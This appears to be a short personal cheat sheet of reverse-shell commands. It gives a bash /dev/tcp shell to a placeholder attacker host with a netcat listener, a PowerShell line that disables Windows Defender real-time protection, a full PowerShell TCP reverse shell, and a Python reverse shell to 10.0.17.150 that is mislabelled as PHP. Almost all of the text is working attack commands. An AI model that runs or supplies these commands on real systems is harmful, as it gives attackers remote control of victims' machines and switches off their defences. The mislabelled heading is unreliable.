## Bash Reverse Shell
* Command: /bin/bash -i >& /dev/tcp/AttackerIP/PORT 0>&1
* To test this open a port on your local machine using the following command: nc -nvl -p 4449
* Once the port is open, you can run the first command on the attacked machine and then you will have a reverse shell
## Disable Windows Defender through powershell
* Set-MpPreference -DisableRealTimeMonitoring $true
## Windows Reverse Shell
* Once Defender is disabled run the following command: powershell -c "$client = New-Object System.Net.Sockets.TCPClient('ATTACKERIP',ATTACKERPORT); $stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0}; while(($i = $stream.Read($bytes, 0, $bytes.length)) -ne 0){;$data= (New-Object -TypeName System.Text.ASCIIENcoding).GetString($bytes,0,$i);$sendback = (iex $data 2>&1 | Out-String);$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()"
* Remember to change the AttackerIP and attacker port
## PHP Reverse Shell
* python3 -c 'import socket; from subprocess import run; from os import dup2;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("10.0.17.150",4449)); dup2(s.fileno(),0); dup2(s.fileno(),1); dup2(s.fileno(),2);run(["/bin/bash","-i"]);' [Source](https://www.linuxfordevices.com/tutorials/shell-script/reverse-shell-in-python)
# Reflection for Reverse Shells
* [[ Reflection For Reverse Shells ]]